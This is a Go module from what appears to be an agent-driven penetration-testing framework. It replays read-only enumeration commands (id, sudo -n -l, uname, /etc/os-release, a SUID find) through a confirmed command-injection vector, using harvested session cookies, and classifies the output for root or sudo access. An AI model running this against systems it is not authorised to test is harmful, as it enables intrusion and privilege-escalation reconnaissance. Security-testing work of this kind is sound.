package core

// CommandInjectionPrivesc turns a CONFIRMED os_command_injection finding into
// post-exploitation evidence: it replays read-only enumeration commands
// through the injection vector the agent already verified, so the knowledge
// graph learns what the injected process could actually do.
//
// The agent supplies the exact injection recipe in the `injection` payload:
// the target URL, HTTP method, the vulnerable parameter (param), which input
// vector the parameter travels in (query/form/json/header/path), and a
// payload_template containing the literal `{cmd}` placeholder — the template
// is the confirmed os_command_injection payload shape (e.g. `; {cmd}`), so
// this module never has to re-guess separators.
//
// Every command run is strictly read-only enumeration:
//
//	id, sudo -n -l, uname -a, cat /etc/os-release,
//	find / -maxdepth 4 -perm -4000 -type f 2>/dev/null | head -20
//
// Verdict rows: `uid=0` in the id output confirms root execution,
// `NOPASSWD` in the sudo output confirms passwordless sudo, the SUID file
// list and the kernel/OS version lines are informational inventory. When no
// command produced any signal, a single inconclusive row reports it so the
// run never looks like a silent no-op. A template without the `{cmd}`
// placeholder yields a single error row for the same reason.
//
// Session-aware: injection endpoints frequently sit behind a login, so the
// module attaches harvested session cookies to every probe.

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"
)

// privescStatus values are the observable per-row outcomes.
const (
	privescStatusConfirmed     = "confirmed"
	privescStatusInformational = "informational"
	privescStatusInconclusive  = "inconclusive"
	privescStatusError         = "error"
)

// cmdPlaceholder is the literal token the payload_template must contain; it
// is replaced with each enumeration command before the request is built.
const cmdPlaceholder = "{cmd}"

// privescCommandTimeout bounds one injected request.
const privescCommandTimeout = 10 * time.Second

// privescCommands is the fixed read-only enumeration runlist. Order matters
// for the summary row: the strongest signal (root) is evaluated first in
// executeCommand via the analyze hooks below.
var privescCommands = []string{
	"id",
	"sudo -n -l",
	"uname -a",
	"cat /etc/os-release",
	"find / -maxdepth 4 -perm -4000 -type f 2>/dev/null | head -20",
}

// CommandInjectionPrivescResult is one finding row of the privesc run.
type CommandInjectionPrivescResult struct {
	Target  string `json:"target"`
	Command string `json:"command,omitempty"`
	Status  string `json:"status"`
	Detail  string `json:"detail,omitempty"`
}

// CommandInjectionPrivesc executes the command_injection_privesc technique.
type CommandInjectionPrivesc struct {
	BaseModule
	Target          string
	InjectionURL    string
	Method          string
	Param           string
	VectorName      string
	PayloadTemplate string

	// parsed is resolved once per Execute run.
	parsedURL *url.URL
	vector    InputVector

	results []CommandInjectionPrivescResult
}

// NewCommandInjectionPrivesc creates a new instance of CommandInjectionPrivesc.
func NewCommandInjectionPrivesc(target string) *CommandInjectionPrivesc {
	return &CommandInjectionPrivesc{
		BaseModule: BaseModule{
			Client:     NewHTTPClient(privescCommandTimeout),
			MaxThreads: 1, // serial: five commands, injection endpoints are stateful
		},
		Target: EnsureHTTPPrefix(target),
	}
}

// SetCookies satisfies SessionAware so the real executor can feed it cookies.
func (m *CommandInjectionPrivesc) SetCookies(cookies string) {
	m.BaseModule.SetCookies(cookies)
}

// privescVectorFromName maps the payload's vector name onto the shared
// InputVector types, defaulting to the query parameter vector (the most
// common injection surface and what os_command_injection tests first).
// For path-segment vectors the key must carry the "path[i]" index form the
// base request builder expects.
func privescVectorFromName(name, param string) InputVector {
	switch strings.ToLower(strings.TrimSpace(name)) {
	case "", "query", "query_param", "queryparam":
		return InputVector{Type: VectorQueryParam, Key: param}
	case "form", "form_body", "formbody", "body":
		return InputVector{Type: VectorFormBody, Key: param}
	case "json", "json_body", "jsonbody":
		return InputVector{Type: VectorJSONBody, Key: param}
	case "header":
		return InputVector{Type: VectorHeader, Key: param}
	case "path", "path_segment":
		key := param
		if !privescPathKeyFormatOK(key) {
			key = "path[0]"
		}
		return InputVector{Type: VectorPathSegment, Key: key}
	default:
		return InputVector{Type: VectorQueryParam, Key: param}
	}
}

// privescPathKeyFormatOK reports whether key already matches "path[i]".
func privescPathKeyFormatOK(key string) bool {
	var idx int
	if _, err := fmt.Sscanf(key, "path[%d]", &idx); err != nil {
		return false
	}
	return idx >= 0
}

// privescDefaultMethod mirrors os_command_injection: body vectors ride POST,
// everything else is a plain GET.
func privescDefaultMethod(vector InputVector) string {
	if vector.Type == VectorFormBody || vector.Type == VectorJSONBody {
		return http.MethodPost
	}
	return http.MethodGet
}

// Execute runs each enumeration command through the injection template and
// analyzes the captured output.
func (m *CommandInjectionPrivesc) Execute(ctx context.Context) ([]CommandInjectionPrivescResult, error) {
	m.results = make([]CommandInjectionPrivescResult, 0)

	injURL, err := url.Parse(m.InjectionURL)
	if err != nil {
		return nil, fmt.Errorf("command_injection_privesc: invalid injection url: %w", err)
	}

	// A template without the {cmd} placeholder would run the exact same
	// request five times: report the malformed payload as an error row
	// instead of a silent no-op.
	if !strings.Contains(m.PayloadTemplate, cmdPlaceholder) {
		m.results = append(m.results, CommandInjectionPrivescResult{
			Target: m.Target,
			Status: privescStatusError,
			Detail: formatEvidenceDetail(EvidenceWeak,
				fmt.Sprintf("payload_template %q does not contain the %s placeholder; no injection commands were run", m.PayloadTemplate, cmdPlaceholder)),
		})
		return m.results, nil
	}

	m.parsedURL = injURL
	m.vector = privescVectorFromName(m.VectorName, m.Param)

	for _, cmd := range privescCommands {
		if err := ctx.Err(); err != nil {
			return m.results, err
		}
		m.runCommand(ctx, cmd)
	}
	if err := ctx.Err(); err != nil {
		return m.results, err
	}
	return m.results, nil
}

// runCommand substitutes one command into the template, sends the injected
// request, captures the output, records the full PoC, and appends the
// analysis rows.
func (m *CommandInjectionPrivesc) runCommand(ctx context.Context, cmd string) {
	payload := strings.ReplaceAll(m.PayloadTemplate, cmdPlaceholder, cmd)

	method := m.Method
	if method == "" {
		method = privescDefaultMethod(m.vector)
	}

	req, err := m.BaseModule.BuildRequestWithVector(ctx, method, m.parsedURL, m.vector, payload)
	if err != nil || req == nil {
		if err == nil {
			err = fmt.Errorf("failed to build request for vector type %s", m.vector.Type)
		}
		m.addErrorRow(cmd, fmt.Sprintf("request build failed: %v", err))
		return
	}
	if method == http.MethodGet {
		// Keep GET probes bodyless for parity with os_command_injection.
		req.Body = nil
		req.ContentLength = 0
	}
	m.BaseModule.AttachSessionCookies(req, m.vector)

	resp, err := m.BaseModule.Client.Do(req)
	if err != nil {
		m.addErrorRow(cmd, fmt.Sprintf("request failed: %v", err))
		return
	}
	defer resp.Body.Close()

	// Capture at most MaxPoCResponseBytes so evidence stays complete without
	// ballooning the knowledge graph.
	bodyBytes, truncated, readErr := ReadBoundedBodyWithTruncation(resp.Body, MaxPoCResponseBytes)
	if readErr != nil {
		m.addErrorRow(cmd, fmt.Sprintf("failed to read response body: %v", readErr))
		return
	}
	body := string(bodyBytes)

	detail := fmt.Sprintf("command %q output%s: %s", cmd, privescTruncatedNote(truncated), strings.TrimSpace(body))
	// The stored transcript must not embed the harvested session cookie.
	pocReq := req.Clone(req.Context())
	pocReq.Header.Del("Cookie")
	m.BaseModule.RecordFullPoC(
		fmt.Sprintf("Command injection privesc: %s", cmd),
		GenerateCurlCommand(pocReq, nil),
		body,
		resp.StatusCode,
	)

	rows := analyzePrivescOutput(cmd, body)
	if len(rows) == 0 {
		// Output captured but nothing recognizable: still show the analyst
		// what came back instead of dropping the command silently.
		m.appendRow(cmd, privescStatusInconclusive, detail)
		return
	}
	for _, r := range rows {
		m.appendRow(r.command, r.status, r.detail)
	}
}

// privescRow is one analysis verdict for a single command output.
type privescRow struct {
	command, status, detail string
}

// privescTruncatedNote reports when the captured output was cut off, so the
// transcript is not mistaken for a complete listing.
func privescTruncatedNote(truncated bool) string {
	if truncated {
		return " (truncated)"
	}
	return ""
}

// analyzePrivescOutput maps one command's output onto verdict rows. All
// detections are output markers that require successful command execution to
// appear: `uid=` lines come from `id`, `NOPASSWD` lines from `sudo -n -l`.
func analyzePrivescOutput(cmd, body string) []privescRow {
	lines := privescNonEmptyLines(body)
	switch {
	case cmd == "id":
		for _, line := range lines {
			if !strings.HasPrefix(line, "uid=") {
				continue
			}
			if strings.HasPrefix(line, "uid=0") || strings.Contains(line, "uid=0(") {
				return []privescRow{{cmd, privescStatusConfirmed,
					fmt.Sprintf("Root execution confirmed (%s)", line)}}
			}
			return []privescRow{{cmd, privescStatusInformational,
				fmt.Sprintf("Command execution as non-root user (%s)", line)}}
		}
		return nil
	case cmd == "sudo -n -l":
		for _, line := range lines {
			if strings.Contains(line, "NOPASSWD") {
				return []privescRow{{cmd, privescStatusConfirmed,
					fmt.Sprintf("Passwordless sudo confirmed (%s)", line)}}
			}
		}
		return nil
	case cmd == "uname -a":
		if len(lines) == 0 {
			return nil
		}
		return []privescRow{{cmd, privescStatusInformational,
			fmt.Sprintf("Kernel version: %s", lines[0])}}
	case cmd == "cat /etc/os-release":
		if len(lines) == 0 {
			return nil
		}
		return []privescRow{{cmd, privescStatusInformational,
			fmt.Sprintf("OS release: %s", strings.Join(lines, "; "))}}
	case strings.HasPrefix(cmd, "find "):
		if len(lines) == 0 {
			return []privescRow{{cmd, privescStatusInformational,
				"No SUID binaries found in the first 4 directory levels"}}
		}
		return []privescRow{{cmd, privescStatusInformational,
			fmt.Sprintf("SUID binaries found (%d): %s", len(lines), strings.Join(lines, ", "))}}
	}
	return nil
}

// privescNonEmptyLines splits a captured output into non-empty lines,
// dropping ANSI escapes so terminal-colored output still parses.
func privescNonEmptyLines(body string) []string {
	clean := strings.Map(func(r rune) rune {
		if r == 0x1b {
			return -1
		}
		return r
	}, body)
	var lines []string
	for _, line := range strings.Split(clean, "\n") {
		line = strings.TrimSpace(line)
		line = strings.TrimPrefix(line, "0m") // ANSI reset remnants after ESC drop
		if line != "" {
			lines = append(lines, line)
		}
	}
	return lines
}

// appendRow records one result row under the module lock.
func (m *CommandInjectionPrivesc) appendRow(command, status, detail string) {
	m.results = append(m.results, CommandInjectionPrivescResult{
		Target:  m.Target,
		Command: command,
		Status:  status,
		Detail:  detail,
	})
}

// addErrorRow records a per-command failure so a transport outage cannot look
// like a clean scan.
func (m *CommandInjectionPrivesc) addErrorRow(command, detail string) {
	m.appendRow(command, privescStatusError, detail)
}

func init() {
	RegisterModule("command_injection_privesc", func(payload map[string]any, onLog func(string)) (ExecutableModule, error) {
		injection, _ := payload["injection"].(map[string]any)
		if injection == nil {
			// Fall back to the flat payload shape so the executor's
			// session-awareness probe (a dummy target-only payload) still
			// constructs the module; required-field validation happens at
			// Execute time instead of rejecting the factory call.
			injection = payload
		}
		injURL := PayloadString(injection, "url", "")
		param := PayloadString(injection, "param", "")
		template := PayloadString(injection, "payload_template", "")

		target := PayloadString(payload, "url", PayloadString(payload, "target", injURL))
		onLog(fmt.Sprintf("Starting CommandInjectionPrivesc on: %s", target))

		tester := NewCommandInjectionPrivesc(target)
		tester.InjectionURL = injURL
		tester.Param = param
		tester.PayloadTemplate = template
		tester.Method = strings.ToUpper(strings.TrimSpace(PayloadString(injection, "method", "")))
		tester.VectorName = PayloadString(injection, "vector", "")
		if cookies := PayloadString(payload, "cookies", ""); cookies != "" {
			tester.SetCookies(cookies)
		}

		return ModuleWrapper{
			Module: tester,
			ExecuteFunc: func(ctx context.Context) (any, error) {
				if tester.InjectionURL == "" {
					return nil, fmt.Errorf("command_injection_privesc: injection url is required")
				}
				if tester.Param == "" {
					return nil, fmt.Errorf("command_injection_privesc: injection param is required")
				}
				if tester.PayloadTemplate == "" {
					return nil, fmt.Errorf("command_injection_privesc: injection payload_template is required")
				}
				return tester.Execute(ctx)
			},
		}, nil
	})
}
